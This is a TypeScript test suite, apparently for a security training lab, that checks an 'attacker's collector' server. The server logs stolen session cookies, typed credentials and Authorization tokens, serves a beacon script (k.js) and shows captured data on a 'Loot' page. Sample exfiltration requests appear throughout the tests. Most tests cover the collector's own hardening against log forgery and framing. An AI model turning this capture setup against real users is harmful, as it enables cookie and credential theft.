import { beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { request } from "node:http";
import { ORIGINS, clearCollector, collectorLog } from "./helpers.ts";

// The attacker's collector (attacker/collector.py), published by the gateway on 127.0.0.1:8091.

const collector = new URL(ORIGINS.collector);

/** A raw request, so the Host header can be anything (fetch always sends the URL's host). */
function raw(headers: Record<string, string>, path = "/log.txt"): Promise<{ status: number; headers: Record<string, string | string[] | undefined> }> {
  return new Promise((resolve, reject) => {
    const req = request({ host: collector.hostname, port: collector.port, path, headers, timeout: 10_000 }, (res) => {
      res.resume();
      resolve({ status: res.statusCode ?? 0, headers: res.headers });
    });
    req.on("timeout", () => req.destroy(new Error("timed out")));
    req.on("error", reject);
    req.end();
  });
}

const get = (path: string, init: RequestInit = {}) => fetch(`${ORIGINS.collector}${path}`, { ...init, signal: AbortSignal.timeout(10_000) });

beforeEach(clearCollector);

test("a payload's GET and POST land in the log", async () => {
  assert.equal((await get("/c?nordvik_session=abc")).status, 204);
  const post = await get("/k", { method: "POST", headers: { "content-type": "text/plain" }, body: "erik.lund x" });
  assert.equal(post.status, 204);
  const log = await collectorLog();
  assert.match(log, /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ GET \/c\?nordvik_session=abc$/m);
  assert.match(log, /POST \/k erik\.lund x/);
});

test("control characters in a logged value become · and cannot forge a log line", async () => {
  await get("/k", { method: "POST", body: "a\nZ GET /forged\tb" });
  const log = await collectorLog();
  assert.match(log, /POST \/k a·Z GET \/forged·b/);
  assert.doesNotMatch(log, /^Z GET \/forged/m);
});

test("a body over 16 KB is refused and not logged", async () => {
  const r = await get("/c", { method: "POST", body: "x".repeat(16 * 1024 + 1) });
  assert.equal(r.status, 413);
  assert.doesNotMatch(await collectorLog(), /POST \/c/);
});

test("a long body is logged capped at 2000 characters", async () => {
  await get("/c", { method: "POST", body: "y".repeat(5000) });
  const line = (await collectorLog()).split("\n").find((l) => l.includes("POST /c "))!;
  assert.ok(line, "the POST is logged");
  assert.equal(line.split("POST /c ")[1]!.length, 2000);
});

test("the loot page escapes what it shows", async () => {
  // The log decodes the query (a stolen cookie reads as it was), so an unescaped page would carry live markup.
  await get(`/c?${encodeURIComponent("<b>x</b>")}`);
  assert.match(await collectorLog(), /GET \/c\?<b>x<\/b>$/m);
  const res = await get("/");
  assert.equal(res.status, 200);
  assert.match(res.headers.get("content-type") ?? "", /^text\/html; charset=utf-8/);
  const csp = res.headers.get("content-security-policy") ?? "";
  assert.match(csp, /default-src 'none'; style-src 'unsafe-inline'/);
  assert.match(csp, /frame-ancestors 'none'/);
  const page = await res.text();
  assert.match(page, /&lt;b&gt;/);
  assert.doesNotMatch(page, /<b>x/);
  assert.doesNotMatch(page, /<script/i);
  assert.match(page, /<meta http-equiv="refresh" content="3">/);
  assert.match(page, /<title>Loot<\/title>/);
});

test("k.js is served as JavaScript, and its fetch is logged", async () => {
  const res = await get("/k.js");
  assert.equal(res.status, 200);
  assert.match(res.headers.get("content-type") ?? "", /^text\/javascript/);
  const js = await res.text();
  assert.match(js, /sendBeacon/);
  assert.match(js, /document\.currentScript\.src/);
  assert.match(await collectorLog(), /GET \/k\.js/);
});

test("every answer is nosniff and no-store; unknown paths are 404", async () => {
  for (const [path, status] of [["/", 200], ["/log.txt", 200], ["/c", 204], ["/k.js", 200], ["/nope", 404], ["/log.txt/x", 404]] as const) {
    const res = await get(path);
    assert.equal(res.status, status, path);
    assert.equal(res.headers.get("x-content-type-options"), "nosniff", path);
    assert.equal(res.headers.get("cache-control"), "no-store", path);
  }
  const txt = await get("/log.txt");
  assert.equal(txt.headers.get("content-type"), "text/plain; charset=utf-8");
});

test("the log page shows at most the last 200 lines", async () => {
  for (let i = 0; i < 210; i++) await get(`/c?n=${i}`);
  const lines = (await collectorLog()).trim().split("\n");
  assert.equal(lines.length, 200);
  assert.match(lines.at(-1)!, /GET \/c\?n=209$/);
  assert.match(lines[0]!, /GET \/c\?n=10$/);
});

test("a cross-site request is refused", async () => {
  assert.equal((await raw({ host: collector.host, "sec-fetch-site": "cross-site" })).status, 403);
  assert.equal((await raw({ host: collector.host, "sec-fetch-site": "same-site" })).status, 200, "control: same-site passes");
});

test("a wrong Host is refused", async () => {
  assert.equal((await raw({ host: collector.host })).status, 200, "control: its own host");
  assert.equal((await raw({ host: `localhost:${collector.port}` })).status, 403);
  assert.equal((await raw({ host: `evil.example:${collector.port}` })).status, 403);
});

test("nothing may frame the collector, on refusals too", async () => {
  for (const headers of [{ host: collector.host }, { host: `evil.example:${collector.port}` }]) {
    const csp = String((await raw(headers, "/")).headers["content-security-policy"] ?? "");
    assert.match(csp, /frame-ancestors 'none'/, headers.host);
  }
});

test("an /oob/ request is logged with its Authorization header, escaped, and answered 200 with no body", async () => {
  // A raw request: a tab in a header value is legal HTTP, and fetch would not let a control character through.
  const sent = await new Promise<{ status: number; body: string }>((resolve, reject) => {
    const req = request(
      {
        host: collector.hostname,
        port: collector.port,
        method: "POST",
        path: "/oob/a%0aZ%20GET%20/forged?x=1",
        timeout: 10_000,
        headers: { host: collector.host, "user-agent": "probe\tagent", authorization: `Bearer tok\ten ${"x".repeat(300)}`, "content-length": "0" },
      },
      (res) => {
        let body = "";
        res.on("data", (c) => (body += c));
        res.on("end", () => resolve({ status: res.statusCode ?? 0, body }));
      },
    );
    req.on("timeout", () => req.destroy(new Error("timed out")));
    req.on("error", reject);
    req.end();
  });
  assert.deepEqual(sent, { status: 200, body: "" });
  const lines = (await collectorLog()).trim().split("\n");
  assert.equal(lines.length, 1, "one line, no forged line");
  const line = lines[0]!;
  assert.match(line, /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ POST \/oob\/a·Z GET \/forged\?x=1 from=\d+\.\d+\.\d+\.\d+ ua=\[probe·agent\] auth=\[Bearer tok·en x+\]$/, line);
  assert.equal(line.split("auth=[")[1]!.length - 1, 200, "the Authorization value is capped at 200 characters");
});

test("terminal escapes, C1 controls, line separators and bidi overrides in a logged /oob/ path become ·", async () => {
  // ESC, a C1 control (U+009B), U+2028, U+202E (right-to-left override) and U+2066 (isolate).
  await get("/oob/e%1b[2Jx%c2%9by%e2%80%a8z%e2%80%aeq%e2%81%a6r");
  const log = await collectorLog();
  assert.match(log, /GET \/oob\/e·\[2Jx·y·z·q·r from=/, log);
  // eslint-disable-next-line no-control-regex
  assert.doesNotMatch(log, new RegExp("[\\x1b\\x9b\\u2028\\u202e\\u2066]"));
});

test("GET and HEAD /oob/ are logged and answered 200 too; a path that only starts with /oob is not an /oob/ request", async () => {
  assert.equal((await get("/oob/one")).status, 200);
  assert.equal((await get("/oob/two", { method: "HEAD" })).status, 200);
  assert.equal((await get("/oobx")).status, 404);
  assert.equal((await get("/oob")).status, 404);
  const log = await collectorLog();
  assert.match(log, /GET \/oob\/one from=\S+ ua=\[[^\]]*\] auth=\[\]$/m);
  assert.match(log, /HEAD \/oob\/two from=/);
  assert.doesNotMatch(log, /oobx/);
});
